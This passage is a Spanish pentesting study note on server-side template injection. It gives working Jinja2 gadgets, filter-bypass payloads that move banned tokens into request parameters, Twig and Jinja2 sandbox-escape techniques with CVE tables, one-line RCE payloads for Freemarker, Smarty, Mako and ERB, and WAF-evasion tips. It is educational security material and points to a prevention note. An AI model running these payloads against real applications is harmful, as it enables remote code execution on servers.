---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Server-Side/SSTI
Descripción: "Gadgets cortos en vez de la cadena de libro, mover los tokens prohibidos a request, y los CVE que han roto el sandbox de Jinja2 y de Twig"
Fecha de actualización: 2026-12-28
Nota previa: "[[03 - Explotación de SSTI - Twig]]"
Nota siguiente: "[[05 - SSTI en motores de JavaScript y .NET]]"
Area: "[[SSTI.base|SSTI]]"
---

Los payloads "de libro" ([[02 - Explotación de SSTI - Jinja2|`self.__init__.__globals__...`]]) son verbosos y están **llenos de guiones bajos y keywords** que cualquier filtro bloquea. En producción te encuentras dos defensas: **filtros de caracteres/keywords** (vetan `_`, `.`, comillas, `class`, `globals`…) y **sandboxes del motor** (Jinja2 `SandboxedEnvironment`, Twig `SandboxPolicy`). Esta nota las sortea.

# Jinja2: gadgets más limpios

En lugar de la cadena larga, los objetos globales del entorno Flask/Jinja alcanzan `os` con mucho menos ruido:

```jinja2
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

<mark style="background: #ADCCFFA6;">`cycler`, `lipsum`, `joiner` y `namespace` son globales de Jinja accesibles directamente</mark>, y `request` existe en cualquier app Flask — todos llevan a `__globals__` sin pasar por `self.__init__`.

> [!important]+ Esto NO es escape de sandbox
> Estos gadgets (y los bypasses de filtros de abajo) aplican a entornos **sin** `SandboxedEnvironment`, donde lo que estorba es un filtro de caracteres/WAF. El `SandboxedEnvironment` **bloquea por diseño** el acceso a dunders (`__init__`, `__globals__`), así que aquí no funcionan: contra el sandbox hay que usar los **CVE de escape** (más abajo).

# Bypass de filtros de caracteres y keywords

La técnica madre: <mark style="background: #FF5582A6;">no escribir el string prohibido en el payload, sino **traerlo de `request`**</mark> (args, cookies, values) en tiempo de ejecución. Así nada vetado aparece literal.

- **Sin guion bajo `_`** ni keywords: pasar el atributo por parámetro con el filtro `|attr`:

```jinja2
{{ lipsum|attr(request.args.g)|attr(request.args.gi)(request.args.o)|attr(request.args.p)(request.args.c)|attr(request.args.r)() }}
```

con `?g=__globals__&gi=__getitem__&o=os&p=popen&c=id&r=read`. <mark style="background: #FFB8EBA6;">Ni un solo guion bajo, ni un punto, ni una comilla en el cuerpo del payload</mark>: todo viaja en la query, que el filtro de plantilla no inspecciona. La clave es encadenar `|attr` con `__getitem__` para indexar sin corchetes ni puntos.

- **Sin punto `.`**: usar notación `[]` y `|attr`:

```jinja2
{{ request["application"]["__globals__"]["os"]["popen"]("id")["read"]() }}
```

- **Sin comillas**: construir los strings desde `request` o concatenando con `~`; o sacar caracteres con `request.args`.
- **Keyword filtrada** (`class`, `mro`, `globals`): partirla y concatenar — `request.args` o `"__cl"~"ass__"` — para que el WAF no la vea entera.

> [!important]+ El patrón general
> Cuando un filtro veta caracteres/palabras, <mark style="background: #8000E1A6;">mueve esos tokens a un canal que el filtro no inspecciona</mark> (`request.args`, `request.cookies`) y reconstrúyelos en runtime con `|attr` y `[]`. Es la idea que rompe casi cualquier blacklist de SSTI en Jinja2.

# Escapar del `SandboxedEnvironment` de Jinja2

> [!important]+ Primero: comprueba si hay sandbox siquiera
> `SandboxedEnvironment` **no es el modo por defecto**. Hay que instanciarlo a propósito (`from jinja2.sandbox import SandboxedEnvironment`), y <mark style="background: #FF5582A6;">la inmensa mayoría de las apps Flask usan el `Environment` normal</mark>, que no bloquea nada. El síntoma que los distingue, con el mensaje literal de `jinja2/sandbox.py`:
>
> ```text
> con sandbox:  access to attribute '__class__' of 'str' object is unsafe.
> sin sandbox:  <class 'str'>
> ```
>
> Matiz que se pasa por alto: `unsafe_undefined()` **no lanza la excepción al acceder**, devuelve un `Undefined` con `exc=SecurityError`. El `SecurityError` salta cuando *usas* el valor. Por eso un `{{ "".__class__ }}` a secas puede renderizar vacío y parecer un filtro, cuando es el sandbox. Haz esta prueba antes de buscar un CVE de escape — nueve de cada diez veces no hay sandbox que escapar.

El `SandboxedEnvironment` bloquea el acceso a atributos "inseguros" (los que empiezan por `_`). Pero **se ha escapado repetidamente** a través del método `str.format`, que el sandbox no interceptaba bien:

| CVE | Corregido en | CVSS (NVD) | Mecanismo y condición |
| - | - | - | - |
| `CVE-2024-56326` | **3.1.5** | 7.8 · *High* | Guardar una referencia a `str.format` y pasarla a un filtro elude la intercepción del sandbox. <mark style="background: #FFB8EBA6;">**Requiere** que la app tenga un *filtro custom* que invoque el callable que recibe</mark> — ningún filtro built-in lo dispara, por eso el CNA lo puntuó 5.4 y NVD 7.8 |
| `CVE-2025-27516` | **3.1.6** | 8.8 · *High* | `{{ ""|attr("format") }}` obtiene la referencia al método `format` saltándose la validación de atributos del entorno. Sin condiciones extra: por eso puntúa más alto |

<mark style="background: #FFB86CA6;">Comprueba siempre la versión</mark> —`{{ lipsum.__globals__["jinja2"].__version__ }}`—: por debajo de **3.1.6**, el sandbox es explotable con payloads relativamente simples. Trátalo como barrera dura pero **no infranqueable**.

# Twig: bypass del sandbox

La `SandboxPolicy` de Twig limita tags/filtros/funciones permitidos. Vías de evasión:

- **Filtros permitidos con callback**: `filter`, `map`, `reduce` aceptan una función PHP → `{{ ['id']|map('system') }}` ejecuta aunque `system` no esté en la whitelist. Funciona con el sandbox **no** global; bajo `SandboxPolicy` global, `filter`/`map`/`reduce` ya exigen un `Closure` (no un string-callback), **con independencia de `CVE-2022-23614`** — ese CVE parcheó el filtro `sort`, que era la excepción que no lo validaba (*"disallow non-closures in the `sort` filter when the sandbox is enabled"*).
- **`_self.env`** (Twig **1.x**): `{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}`.
- **CVEs de escape del sandbox**, todos verificados contra NVD el 2026-12-27:

| CVE | Corregido en | CVSS (NVD) | Qué consigue |
| - | - | - | - |
| `CVE-2022-23614` | 2.14.11 · 3.3.8 | hasta 9.8 · *Critical* | El filtro `sort` era el único que no validaba el callback bajo sandbox → **RCE** |
| `CVE-2024-45411` | 1.44.8 · 2.16.1 · **3.14.0** | 8.6 · *High* | Incluir una plantilla precargada fuera del contexto sandbox → **RCE** |
| `CVE-2026-46635` | **3.26.0** | 5.3 · *Medium* | El filtro `column` lee propiedades fuera de la allowlist → **fuga de datos**, no RCE |
| `CVE-2026-48808` | **3.27.0** | 7.5 · *High* | Bypass residual del parche anterior; solo bajo sandboxing vía `SourcePolicyInterface` |

<mark style="background: #FFB86CA6;">El sandbox de Twig ha caído cuatro veces en cuatro años</mark>, igual que el de Jinja2. Trátalo como una barrera que sube el coste, no como un muro: lo primero es siempre la versión.

> [!warning]+ El reloj corre en contra del payload de callback
> `checkArrow` marca tres épocas (detalle y código en [[03 - Explotación de SSTI - Twig|la nota 03]]): hasta 3.14 el *string-callback* pasa sin más fuera del sandbox; desde **3.15** emite un *deprecation* que puede quedar en el log de la app; y en **Twig 4.0** los filtros tipan el parámetro como `\Closure`, así que `'system'` ni se acepta. Twig 4.0.0-BETA3 es del 2026-12-21: en objetivos actualizados de 2027 en adelante, esta vía deja de existir y hay que ir al wrapper del CMS o a un CVE de escape.

# Otros motores (referencia rápida)

| Motor | Lenguaje | Payload RCE típico |
| - | - | - |
| Freemarker | Java | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity | Java | reflexión Java: `#set($e="e")$e.getClass().forName("java.lang.Runtime")...` — cadena completa en [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md#velocity) |
| Smarty | PHP | `{system('id')}` / `{php}...{/php}` (según versión) |
| Mako | Python | `${self.module.cache.util.os.system("id")}` |
| ERB | Ruby | `<%= \`id\` %>` |

# Evasión de WAF

Ofuscar el payload SSTI: espacios/saltos, **comentarios de plantilla** (`{# #}` en Jinja), concatenación de strings (`~`), y encoding según el contexto. La lógica es la de cualquier [[12 - Evasión de WAF y restricciones del servidor|evasión de WAF]].

> [!example]+ Proyecto del catálogo
> La lista fija de escapes de `tplmap` falla contra una configuración concreta: el [[19 - Constructor de escapes de plantillas]] introspecciona en vivo el `SandboxedEnvironment` real del objetivo y deriva el escape que funciona **ahí**.

> [!info]+ Fuentes
> - [PayloadsAllTheThings — SSTI (bypass)](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md) · [HackTricks — Jinja2 bypass](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection/jinja2-ssti)
> - [Hackmanit — Template injection table](https://github.com/Hackmanit/template-injection-table) · [PortSwigger — SSTI](https://portswigger.net/web-security/server-side-template-injection)

Vista la evasión, el reverso defensivo —cómo se cierra de verdad una SSTI— es la [[07 - Prevención de SSTI]].
